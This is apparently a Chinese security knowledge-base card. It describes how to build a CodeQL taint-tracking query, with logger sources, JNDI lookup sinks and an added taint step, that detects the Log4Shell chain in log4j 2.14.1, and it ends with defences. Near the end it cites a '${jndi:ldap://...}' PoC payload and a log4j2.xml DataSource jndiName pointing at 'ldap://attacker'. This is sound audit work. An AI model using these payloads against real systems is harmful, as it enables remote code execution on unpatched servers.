---
id: code-analysis-sast-codeql-log4j-jndi-logger-source-taint
title: CodeQL 挖 Log4j JNDI 注入：Logger 单参数日志方法作 source + Context.lookup sink，补 createEvent→LoggerConfig.log 污点边才能检出 Log4Shell 链
type: scenario
domain: code-analysis
path: code-analysis/static/sast
technique: codeql-log4j-jndi-logger-source-taint
aliases:
- CodeQL Log4j JNDI
- Log4Shell CodeQL 检测
- Logger source lookup sink
- isAdditionalTaintStep createEvent
- ReusableLogEventFactory 污点断链
- 日志入口污点分析
tags:
- codeql
- sast
- taint-tracking
- log4j2
- jndi
- log4shell
- java
- code-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V855
  verified_at: '2026-11-16T10:03:08+08:00'
  notes: 已对照 10155 原文与 14 张图片核对：建库命令/JDK9 toolchain/modules 精简、Context RefType 与 lookup sink、logIfEnabled 第 4 参与单参数 error/fatal/info/debug/trace source 两版、RegexFilter 限制、Logger#log 子类覆盖、ReusableSimpleMessage 实际对象、createEvent 第六参→LoggerConfig.log 第一参断链与 isAdditionalTaintStep 补边、最终 113 步 Log4Shell 链、DataSourceConnectionSource @PluginAttribute jndiName→lookup（dnslog 9b89e78d.dns.1433.eu.org）均与原文/截图一致。修正：将 28 条结果标注为第一版 logIfEnabled-source 查询（img03）。原文以 log4j 2.14.1 为分析目标、非受影响区间，未设 affected_versions 正确；文章未提 CVE。未验证点：本地未复跑 CodeQL 查询。
---

## 一句话结论

用 CodeQL 对 log4j-core/log4j-api（原文以 2.14.1 建库）做全局污点追踪挖 JNDI 注入：把 `AbstractLogger` 上单参数 `error`（及同类 fatal/info/debug/trace）日志方法的 message 形参定义为 source，把 `javax.naming.Context`/`InitialContext`（以及 Spring/Shiro 的 JNDI 包装类）的 `lookup` 实参定义为 sink；默认模型追不到 Log4Shell，是因为污点经过 `ReusableLogEventFactory#createEvent` 的返回值 `LogEvent` 流入 `LoggerConfig#log` 时断链，需用 `isAdditionalTaintStep` 把 createEvent 的第 6 个参数 Message 与 LoggerConfig#log 的第 1 个参数 LogEvent 连起来，才能报出 message → StrSubstitutor → JndiLookup → JndiManager.lookup 的完整链。

## 原理

- **建库**：`CodeQL database create Log4jDB --language=java --overwrite --command="mvn clean install -Dmaven.test.skip=true"`；`log4j-api-java9`/`log4j-core-java9` 需要 JDK9，在 `~/.m2/toolchains.xml` 里配置 JDK9 的 toolchain，并把根 POM 的 modules 精简为 api/core 及其 java9 模块。
- **定义 Context 与 sink**：用 `RefType` 聚集可能发起 JNDI 请求的类型——`javax.naming.Context`、`javax.naming.InitialContext`、`org.springframework.jndi.JndiCallback/JndiTemplate/JndiLocatorDelegate`、`org.apache.shiro.jndi.JndiCallback`，并用 `matches("%JndiCallback")`/`%JndiLocatorDelegate`/`%JndiTemplate` 兜底自定义实现；查询 `parseExpression.getDeclaringType() instanceof Context and parseExpression.hasName("lookup")`。
- **原文查到的 sink**：`DataSourceConnectionSource#createConnectionSource`（`@PluginAttribute("jndiName")` 参数直接 `new InitialContext().lookup(jndiName)`）与 `JndiManager#lookup`（`this.context.lookup(name)`）。
- **定义 source 的两版做法**：
  1. 先把 `AbstractLogger#logIfEnabled` 的第 4 个参数（message）当 source；能出结果，但实际代码常直接调用不带 Marker 的 `error/info/...`，该模型覆盖不全。
  2. 改成把 `AbstractLogger` 上「单参数、方法名为 error/fatal/info/debug/trace」的方法的第 0 个形参当 source：`this.getDeclaringType() instanceof Logger and this.hasName("error") and this.getNumberOfParameters() = 1`，source 数量更多、更贴近真实调用。
- **默认模型的漏报原因**（原文逐链分析）：
  - 经 `RegexFilter` 的链只有在日志配置了 `Filter=RegexFilter` 时才会继续执行，默认配置下不成立。
  - `AbstractLogger#tryLogMessage` 里 CodeQL 看到的是 `AbstractLogger#log`，而运行时经子类 `Logger#log` 覆盖方法，调用图与实际不一致。
  - `MutableLogEvent#setMessage` 处 CodeQL 判为 `ReusableObjectMessage.formatTo`，但 `MessageFactory` 实际创建的是 `ReusableSimpleMessage`，模型与实际对象类型不一致。
  - 关键断点：`ReusableLogEventFactory#createEvent` 返回 `LogEvent`，随后 `LoggerConfig#log(logEvent, ...)` 消费该对象；CodeQL 不把返回对象的污点继续传下去，因此从 message 到 lookup 的流断在 `createEvent` 之后。
- **补边**：新增 `isAdditionalTaintStep`，条件是 `ReusableLogEventFactory#createEvent` 的 `ma.getArgument(5)`（Message）为 from，`LoggerConfig#log`（2 个参数）的 `ma2.getArgument(0)`（LogEvent）为 to；补上后即可查出完整 Log4Shell 链（路径中可见 `StrSubstitutor/StructuredDataLookup/RingBufferLogEvent/StructuredDataMessage → JndiLookup → JndiManager.lookup`）。
- **为什么这类查询值得写**：日志框架的 message 是常见外部输入，而 JNDI lookup 是 RCE 级 sink；CodeQL 默认 `RemoteFlowSource` 主要覆盖 HTTP 请求，日志入口需要按框架自行定义 source，否则漏报。

## 触发条件

- 有 CodeQL CLI 与可构建的 Java 项目（Maven/源码完整）；分析 Log4j 自身或使用 Log4j2 的业务代码库。
- 目标代码的日志入口接收外部输入（HTTP 参数、MQ、RPC 等最终进入 logger.error/info/... 的 message）。
- 代码中可能存在 JNDI lookup 型 sink（直接调用或经 Spring/Shiro JNDI 包装类）。
- 需要在官方库模型缺失处自行补 `isAdditionalTaintStep`/dataExtensions 才能覆盖跨对象返回值的流。

## 利用步骤

1. 建库（必要时配置 JDK9 toolchain 与精简 modules）。
2. 写第一版查询：Context RefType + `isLookup` sink + `logIfEnabled` 第 4 参 source，跑出候选链。
3. 按实际调用习惯收紧 source 为单参数日志方法的形参，减少噪声并覆盖无 Marker 调用。
4. 对预期存在但未报出的链（如 Log4Shell）逐段核对调用图差异（子类覆盖、工厂实际对象类型），定位断链点。
5. 用 `isAdditionalTaintStep` 把 `createEvent(Message)` 与 `LoggerConfig.log(LogEvent)` 连接，重跑确认全链；最后用真实 PoC（如 `${jndi:ldap://...}` 打 dnslog）验证链的可利用性。

## PoC

核心查询（原文最终版节选）：

```ql
class Context extends RefType {
  Context() {
    this.hasQualifiedName("javax.naming", "Context") or
    this.hasQualifiedName("javax.naming", "InitialContext") or
    this.hasQualifiedName("org.springframework.jndi", "JndiCallback") or
    this.hasQualifiedName("org.springframework.jndi", "JndiTemplate") or
    this.hasQualifiedName("org.springframework.jndi", "JndiLocatorDelegate") or
    this.hasQualifiedName("org.apache.shiro.jndi", "JndiCallback") or
    this.getQualifiedName().matches("%JndiCallback") or
    this.getQualifiedName().matches("%JndiLocatorDelegate") or
    this.getQualifiedName().matches("%JndiTemplate")
  }
}
class Logger extends RefType {
  Logger() { this.hasQualifiedName("org.apache.logging.log4j.spi", "AbstractLogger") }
}
class LoggerInput extends Method {
  LoggerInput() {
    this.getDeclaringType() instanceof Logger and
    this.hasName("error") and this.getNumberOfParameters() = 1
  }
  Parameter getAnUntrustedParameter() { result = this.getParameter(0) }
}
predicate isLookup(Expr arg) {
  exists(MethodAccess ma |
    ma.getMethod().getName() = "lookup" and
    ma.getMethod().getDeclaringType() instanceof Context and
    arg = ma.getArgument(0)
  )
}
class TainttrackLookup extends TaintTracking::Configuration {
  TainttrackLookup() { this = "TainttrackLookup" }
  override predicate isSource(DataFlow::Node source) {
    exists(LoggerInput m | source.asParameter() = m.getAnUntrustedParameter())
  }
  override predicate isAdditionalTaintStep(DataFlow::Node fromNode, DataFlow::Node toNode) {
    exists(MethodAccess ma, MethodAccess ma2 |
      ma.getMethod().getDeclaringType().hasQualifiedName("org.apache.logging.log4j.core.impl", "ReusableLogEventFactory") and
      ma.getMethod().hasName("createEvent") and fromNode.asExpr() = ma.getArgument(5) and
      ma2.getMethod().getDeclaringType().hasQualifiedName("org.apache.logging.log4j.core.config", "LoggerConfig") and
      ma2.getMethod().hasName("log") and ma2.getMethod().getNumberOfParameters() = 2 and
      toNode.asExpr() = ma2.getArgument(0)
    )
  }
  override predicate isSink(DataFlow::Node sink) {
    exists(Expr arg | isLookup(arg) and sink.asExpr() = arg)
  }
}
from TainttrackLookup config, DataFlow::PathNode source, DataFlow::PathNode sink
where config.hasFlowPath(source, sink)
select sink.getNode(), source, sink, "unsafe lookup", source.getNode(), "this is user input"
```

原文第一版 logIfEnabled-source 查询在 2.14.1 代码库上得到 28 条结果（img03）；改用单参数日志方法 source 并补 createEvent→LoggerConfig.log 污点边后，输出了 message → `StrSubstitutor` → `JndiLookup` → `JndiManager.lookup` 的 Log4Shell 链；本卡未复跑。

## 变体与关联

- **其他工具同目标**：Tai-e 静态污点分析检测 Log4Shell（日志入口 call source + InitialContext/JndiManager lookup sink + StringBuilder transfer），见 [[code-analysis-sast-taie-log4shell-taint-detection]]；工具与配置语言不同，可交叉验证。
- **通用补边手法**：AdditionalTaintStep 四类补边与 Partial flow 定位见 [[code-analysis-sast-codeql-additionaltaintstep-partialflow-path-injection]]；JDK/三方库模型缺失用 TaintPreservingCallable/dataExtensions 补，见 [[code-analysis-sast-codeql-custom-taint-steps]]。
- **挖到的配置侧 sink**：`DataSourceConnectionSource` 的 `@PluginAttribute("jndiName")` 可在 log4j2.xml 用 `<DataSource jndiName="ldap://attacker">` 于插件加载时直接触发 `InitialContext.lookup`（原文用 dnslog 验证）；但前提是攻击者能修改日志配置，原文自评价值不大。若业务存在配置注入/模板生成日志配置的入口，可把它当二次利用点；由于新版本对消息 lookup 的修复不一定覆盖该直接调用点，配置面的审计仍有意义。
- **检测范围**：同一套 Context/sink 定义可迁移到其他日志框架与 JNDI 使用点；source 需按框架入口重新定义。

## 检测与防御

- 把此类查询纳入 SAST 基线：对日志入口定义 source，对 `Context.lookup` 系列定义 sink，并对已知跨对象返回的断点维护 additional taint step。
- 修复侧：升级 Log4j 2.17+、关闭/限制消息 lookup，JNDI 只允许必要协议与本地地址。
- 配置侧：审计 log4j2.xml 等配置中的 `DataSource`/`jndiName` 等插件属性是否由不可信输入生成或被低权限修改。
- 运行侧：限制应用出站 LDAP/RMI/DNS，监控 JNDI lookup 与异常远程类加载。
